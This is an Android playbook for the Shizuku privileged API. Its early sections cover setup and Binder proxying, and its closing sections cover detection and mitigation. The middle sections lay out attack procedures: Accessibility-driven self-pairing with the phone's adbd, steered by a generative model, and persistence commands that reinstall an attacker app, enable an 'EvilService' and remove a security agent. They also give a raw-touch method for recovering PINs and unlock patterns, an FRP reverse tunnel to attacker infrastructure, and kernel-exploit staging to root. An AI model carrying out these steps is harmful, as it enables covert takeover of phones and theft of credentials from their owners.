# Shizuku Privileged API — Operational Field Playbook

Shizuku starts a privileged Java process via `app_process` and exposes selected Android system APIs over Binder. The backend runs with the same UID capabilities ADB uses, so an explicitly authorised app can proxy Binder calls to system services without root. It is *not* root: Android permissions, Linux UID checks, SELinux policy, Android version, and OEM restrictions still apply.

| Backend | Effective UID | Typical session lifetime |
|---|---|---|
| ADB / shell | 2000 (`shell`) | Until reboot; may be killed by OEM wireless-debugging revocation |
| root | 0 | Until reboot, or until daemonised as a startup service |

---

## 1. Device preflight (OEM and OS prerequisites)

**When to use:** Before any Shizuku start attempt. Most failures are OEM gating, not Shizuku bugs.

| Requirement | Where | Notes |
|---|---|---|
| Developer Options | Settings → About phone → tap Build number 7× | Hard precondition for wireless debugging |
| USB debugging | Developer Options | MIUI/HyperOS also needs "USB debugging (Security settings)" |
| Wireless debugging | Developer Options (Android 11+) | Enable "Disable adb authorization timeout" to survive long sessions |
| Local-network discovery | App permission / battery policy | ColorOS/OxygenOS: disable permission monitoring; MIUI: allow background activity |
| OEM security wrappers | Settings → Security / Privacy | ColorOS/OxygenOS commonly need the equivalent of "Permission monitoring" off |

Steps:
1. Enable Developer Options and the debugging toggles listed above.
2. If wireless startup keeps failing, allow Shizuku to run in the background — several OEM ROMs suspend local-network discovery when the app is backgrounded.
3. Confirm the current Shizuku backend UID before trusting results: shell-backed = 2000, root-backed = 0.

---

## 2. Starting the privileged service

**When to use:** You need ADB-grade Binder access without a root chain.

### 2.1 Wireless ADB (Android 11+)

1. Enable Developer Options → Wireless debugging and pair the device from the Shizuku app ("Start via Wireless debugging").
2. Keep the session alive; wireless debugging authorisation is revoked on reboot unless re-established.

### 2.2 USB / local ADB one-liner

Precondition: `adb` device list shows the handset authorised.

```
adb shell sh /sdcard/Android/data/moe.shizuku.privileged.api/start.sh
```

Works identically over a network ADB session (`adb connect <IP>:5555`).

### 2.3 Rooted device

Precondition: working `su`.

```
su -c sh /data/adb/shizuku/start.sh
```

### 2.4 Verifying the service is live

```
adb shell dumpsys activity service moe.shizuku.privileged.api | head
adb shell service list | grep shizuku
```

Expected: a running service plus a Binder entry related to `moe.shizuku.privileged.api`. If a command works via direct `adb shell` but fails through Shizuku, compare backend UID, OEM debugging toggles, and trimmed shell permissions.

---

## 3. Elevated shell with rish (Termux)

**When to use:** You need one-off shell commands with shell UID without building an app.

Precondition: Shizuku running; Settings → "Use Shizuku in terminal apps" enabled (downloads `rish`).

```
pkg install wget
wget https://rikka.app/rish/latest -O rish && chmod +x rish

# start elevated shell (inherits the binder connection)
./rish
whoami # -> shell
id # uid=2000(shell) gid=2000(shell) groups=... context=u:r:shell:s0
```

Note: with an ADB/shell backend, rish intentionally drops Termux's environment, because the shell user cannot traverse Termux-private paths.

### 3.1 Reconnaissance from the rish shell

```
ps -A | grep com.facebook.katana
```

```
netstat -tuln
for pid in $(lsof -nP -iTCP -sTCP:LISTEN -t); do
printf "%s -> %s\n" "$pid" "$(cat /proc/$pid/cmdline)";
done
```

```
logcat -d | grep -iE "(error|exception)"
```

```
pm list users
dumpsys user
```

---

## 4. Proxying system-service Binder from your own app

**When to use:** You need repeated or structured calls to `package`, `appops`, `settings`, `connectivity`, etc., from a controlled app rather than ad-hoc shell one-liners.

Precondition: Shizuku installed and running; user grants the Shizuku runtime authorisation.

1. Declare the Shizuku permission and the ShizukuProvider in the manifest, and declare the target service(s) as Shizuku service requirements.
2. Wait for the Shizuku Binder to appear.
3. Request authorisation from the user.
4. Wrap the target system-service Binder with `ShizukuBinderWrapper` — this is what makes the transaction execute inside the Shizuku service process (shell/root UID) instead of the caller app's UID.

Manifest skeleton:

```xml
<uses-permission android:name="moe.shizuku.permission.API_23"/>
<uses-permission android:name="moe.shizuku.permission.API_22"/>
<uses-permission android:name="moe.shizuku.permission.API_21"/>

<application ...>
    <provider
        android:name="moe.shizuku.server.ShizukuProvider"
        android:authorities="${applicationId}.shizuku"
        android:multiprocess="false"
        android:enabled="true"
        android:exported="true"
        android:permission="android.permission.INTERACT_ACROSS_USERS_FULL" />
</application>
```

Binder-wrapper pattern:

```java
Shizuku.addBinderReceivedListenerSticky(() -> {
if (Shizuku.checkSelfPermission() != PackageManager.PERMISSION_GRANTED) {
Shizuku.requestPermission(1000);
return;
}

IPackageManager pm = IPackageManager.Stub.asInterface(
new ShizukuBinderWrapper(SystemServiceHelper.getSystemService("package"))
);
});
```

### 4.1 UserService (long-lived privileged process)

**When to use:** You need persistent state, JNI helpers, or repeated Binder operations without spawning shell commands per call.

Precondition: Shizuku API with `UserService` support; the service declared as a separate process in your manifest.

```
Shizuku.UserServiceArgs args = new Shizuku.UserServiceArgs(
new ComponentName(this, AuditService.class))
.daemon(false)
.version(1)
.processNameSuffix("audit");

Shizuku.bindUserService(args, conn);
```

Behaviour: the service runs your own Java/JNI code in a separate process as UID 2000 (shell) for ADB-backed Shizuku, or UID 0 for root-backed Shizuku. It is not a normal app process — some `Context` methods behave differently.

### 4.2 Boundaries that remain

- ADB/shell and root are different privilege levels; `Shizuku.getUid()` returns 2000 or 0.
- Shell permissions change between Android releases and are trimmed by OEMs.
- Shell still cannot read another app's private sandbox (`/data/user/0/`).
- Hidden API restrictions apply to code in the normal app process — move non-SDK logic into a UserService or use a dedicated hidden-API bypass.

---

## 5. AppOps and special-permission tampering

**When to use:** Validate whether a target app or MDM agent tolerates aggressive AppOps/permission manipulation without root.

Precondition: shell-backed session (rish or UserService with UID 2000).

```
cmd appops get com.target.app
cmd appops set --uid com.target.app RUN_IN_BACKGROUND ignore
cmd appops set com.target.app SYSTEM_ALERT_WINDOW allow
```

---

## 6. Per-app network isolation via connectivity chain-3

**When to use:** Test how a target app behaves when a competing security, telemetry, or management package is selectively cut off, while the rest of the device stays online.

Precondition: Android release exposing `cmd connectivity` chain-3 controls (Android 14-era `connectivity` service); state clears on reboot.

```
cmd connectivity set-chain3-enabled true
cmd connectivity set-package-networking-enabled false com.example.agent
cmd connectivity set-package-networking-enabled true com.example.agent
```

---

## 7. Package management, debloat, and split-APK installs

**When to use:** Persistence tests, downgrade checks, debloating, or rapid deployment of helper payloads on a non-rooted handset.

Shell-backed PackageInstaller access (via Shizuku installers such as InstallWithOptions / InstallerX-Revived, or directly through `pm`) turns installation back into an on-device shell-authorised action.

```
pm uninstall --user 0 com.miui.weather2
```

Preconditions and flags:

| Need | Primitive |
|---|---|
| Split APK / batch install | shell-backed `PackageInstaller` session |
| Test-only package | `pm install -t` |
| Replace existing, keep data | `pm install -r` |
| Grant runtime permissions at install | `pm install -g` |
| Set installer identity | `pm install -i <installer>` |
| Android 14 install flags | Shizuku installer front-end |

---

## 8. Work-profile and secondary-user boundaries

**When to use:** Before attempting work-profile bypass or required-app replacement — you need to know which failures are Android policy, not tooling bugs.

Expected errors on managed profiles:

```
INSTALL_FAILED_USER_RESTRICTED
Shell does not have permission to access user X
```

Enumerate the user/profile layout first:

```
pm list users
dumpsys user
```

---

## 9. Accessibility-assisted local Wireless ADB pairing

**When to use:** Adversary simulation and detection engineering — this converts a one-time Wireless Debugging approval into an on-device privilege broker. The chain, not Shizuku, is the finding.

Precondition for reproduction: Android 11+ with an Accessibility service granted by the user, plus an embedded ADB client.

Attack chain:

1. Accessibility service navigates Settings → taps Build number seven times → enables Developer Options → Wireless debugging → opens "Pair device with pairing code" → reads the six-digit code from the UI tree while an overlay hides the workflow.
2. Embedded ADB client pairs with the handset's own `adbd` over `127.0.0.1` — phone is both ADB host and target; no PC or USB cable.
3. Malware launches a helper process under UID 2000 and talks to it over Binder, exactly like a Shizuku-enabled app talking to a shell-backed UserService.

Protocol-level variant:

1. Accessibility launches `Settings.ACTION_APPLICATION_DEVELOPMENT_SETTINGS`.
2. Enables Wireless debugging.
3. Polls the "Pair device with pairing code" modal for the dynamic port and six-digit secret.
4. Embedded client connects to `127.0.0.1:<port>`, establishes TLS, performs the PIN-backed SPAKE2 exchange, authenticates its generated ADB key pair, exchanges peer metadata.
5. Submits ADB commands in shell context.

Capability set after pairing (non-root, shell UID):

- run arbitrary shell commands as uid 2000
- grant itself `WRITE_SECURE_SETTINGS` and modify `Settings.Secure` / `Settings.Global`
- silently install or uninstall APKs
- grant runtime permissions without normal user approval flows
- call shell-reachable Binder APIs and capture low-level input events
- stream the screen via shell-accessible capture paths instead of depending on MediaProjection consent

Navigation without hardcoded OEM coordinates: serialize the live node tree to XML, have a generative model return a target's centre coordinates as JSON, its exact displayed text, or a navigation action such as `SCROLL_DOWN`; then issue `dispatchGesture()`. Detection correlate outbound Accessibility XML transfers with model-like structured responses and subsequent `dispatchGesture()` calls — the semantic decision loop may be remote while the tap is local.

---

## 10. Shell-daemon persistence and helper resurrection

**When to use:** Post-uninstall persistence testing and detection of staged native helpers.

Precondition: local pairing already yields UID 2000.

1. Copy a native helper into `/data/local/tmp` and launch it as a shell-owned process.
2. Because the helper and its staged files live outside the APK sandbox and process lifecycle, removing the package does not terminate it.
3. The helper detects the missing package, reinstalls a cached APK, grants its declared runtime permissions, and rewrites the secure Accessibility settings.

```
pm install -r -g -i com.android.packageinstaller /data/local/tmp/app.apk
pm grant com.attacker android.permission.WRITE_SECURE_SETTINGS
settings put secure enabled_accessibility_services 'com.attacker/.EvilService'
settings put secure accessibility_enabled 1
dumpsys deviceidle whitelist +com.attacker
am set-standby-bucket com.attacker active
pm disable-user --user 0 com.security.agent
pm uninstall -k --user 0 com.security.agent
```

Flag semantics:

| Flag | Effect |
|---|---|
| `-r` | Replace existing package |
| `-g` | Grant all declared runtime permissions |
| `-i` | Set installer identity |
| `uninstall -k --user 0` | Remove for primary user, retain data |

Exact permissions depend on Android release, OEM policy, and SELinux — this is shell access, not root.

---

## 11. Raw-touch credential side channel

**When to use:** Credential capture when `FLAG_SECURE`, custom keyboards, or Accessibility masking block text/screenshot collection.

Precondition: shell UID and read access to `/dev/input/event*`.

```
# Identify the touchscreen and its ABS axis ranges
getevent -lp /dev/input/event2
wm size

# Capture labelled events with timestamps
getevent -lt /dev/input/event2
```

Method:

1. Group `ABS_MT_POSITION_X` and `ABS_MT_POSITION_Y` values at each `SYN_REPORT`.
2. Do not assume raw ABS values are display pixels. Normalise per axis: `pixel=(raw-min)*display_size/(max-min)`.
3. Account for rotation and insets.
4. Calibrate known key centres for the specific OEM layout.
5. Correlate X/Y pairs and timestamps to reconstruct PIN digits or a 3×3 unlock pattern.

Rationale: those controls do not remove events delivered to the input driver.

---

## 12. Reverse tunnelling with FRP

**When to use:** Establish a general-purpose ingress path independent of the app's own C2 channel.

Precondition: shell UID, `frpc` binary staged, reachable FRP server.

1. Stage `frpc` from the shell context.
2. Fetch `serverAddr`, `serverPort`, and `auth.token` at runtime from the attacker's infrastructure.
3. Expose either a loopback command service or a locally reachable ADB endpoint through the FRP server.

---

## 13. Build-specific kernel exploit staging and KernelSU late-load

**When to use:** Escalating from shell to root on a specific firmware; useful as a detection model for the same chain.

Wrapper steps:

1. Collect an exact target profile from JNI/shell-visible sources: `getprop`, `/proc/version`, `uname`, `getconf PAGESIZE`, `ro.build.display.id`.
2. Match codename + build ID + kernel version + ABI + page size against an explicit allowlist (e.g. embedded `profiles.json`); abort on mismatch.
3. Use a Binder-bound Shizuku UserService (or similar helper) to extract the matching native payload into `/data/local/tmp` and execute it as UID 2000 (shell).
4. On success, convert the one-shot kernel primitive into a reusable local root channel — e.g. a privileged daemon or Unix-domain socket such as `temp_su.sock` — so later steps do not rerun the exploit.
5. Stage a `ksud` binary matching the target KMI and late-load KernelSU:

```
getprop ro.build.display.id
getconf PAGESIZE
uname -a
ksud late-load --kmi
```

6. Verify KernelSU activation via `/dev/kernelsu`, `/sys/kernel/kernelsu`, `/data/adb/ksu`.

Detection mirror: Shizuku-authorised app dropping native helpers into `/data/local/tmp`, launching shell-owned payloads, creating local privileged sockets, then invoking `ksud late-load --kmi`, or triggering a soft reboot / `system_server` restart to stabilise the new root environment.

---

## 14. Detection and triage

**When to use:** Enterprise monitoring, mobile MDM audit, incident response on a suspect handset.

| Signal | Command / source | Strength |
|---|---|---|
| Shizuku Binder service present | `adb shell service list \| grep shizuku` | Benign tooling indicator |
| Shizuku service running | `adb shell dumpsys activity service moe.shizuku.privileged.api` | Benign tooling indicator |
| Developer Options / Wireless debugging newly enabled | Settings audit | Strong — prerequisite for non-root Shizuku |
| Accessibility taps on Build number → `APPLICATION_DEVELOPMENT_SETTINGS` launch → Wireless debugging activation → scrape of six-digit pairing modal | Accessibility event log + network | Very strong (sequence, not any single event) |
| ADB TLS/SPAKE2 pairing attempts to `127.0.0.1` on a port just read from the Settings UI | Loopback traffic capture | Very strong |
| Shell-owned helper processes spawned from an app workflow | `/proc` process tree | Strong |
| Writes to `Settings.Secure` / `Settings.Global`; silent `WRITE_SECURE_SETTINGS` grants | Settings audit | Strong |
| `BOOT_COMPLETED` receivers restoring debugging state or reloading stored ADB keys | App manifest + logcat | Strong |
| Persistence helpers: 1×1 foreground activities, silent MediaSession playback, WakeLocks, cross-process `BIND_AUTO_CREATE` / `onServiceDisconnected()` resurrection, writes to `/proc/<pid>/oom_score_adj`, native `mlock()` | Runtime behaviour | Strong |
| Shell-owned executables under `/data/local/tmp`; unexpected `getevent` readers | Filesystem audit | Strong |
| Loopback control listener; outbound FRP sessions; export of ADB certificate/private-key material | Network + filesystem | Strong |
| Doze-whitelist / standby-bucket changes; package disable/uninstall commands | `dumpsys deviceidle whitelist`, `am set-standby-bucket` | Medium-high |

Operational notes:

- A normal Shizuku session does not survive reboot unless rooted and configured as a startup daemon. Malware that stores ADB pairing keys and can re-enable Wireless Debugging (Accessibility + `WRITE_SECURE_SETTINGS` / `Settings.Global` abuse) can reconnect to local `adbd` after boot and recreate the shell helper without root.
- Capability equals what the backend has: on ADB-backed sessions that is the `com.android.shell` surface of that Android build, plus what SELinux permits.
- OEM security layers often break or silently reduce Shizuku functionality. When direct `adb shell` works but Shizuku fails, compare backend UID, OEM toggles, and trimmed shell permissions.

---

## 15. Mitigation

| Control | Action |
|---|---|
| Debugging surfaces | Disable USB and Wireless debugging on production devices |
| Binder exposure | Monitor for services named `moe.shizuku.privileged.api` |
| Managed users | Enforce work-profile/MDM restrictions that strip debugging features |
| Threat modelling | Treat Shizuku-compatible tooling as ADB-equivalent — a post-exploitation force multiplier on non-rooted devices |
| Composite risk | Treat Accessibility + Wireless debugging + shell-backed Binder helpers as one high-risk chain, not three low-severity events |
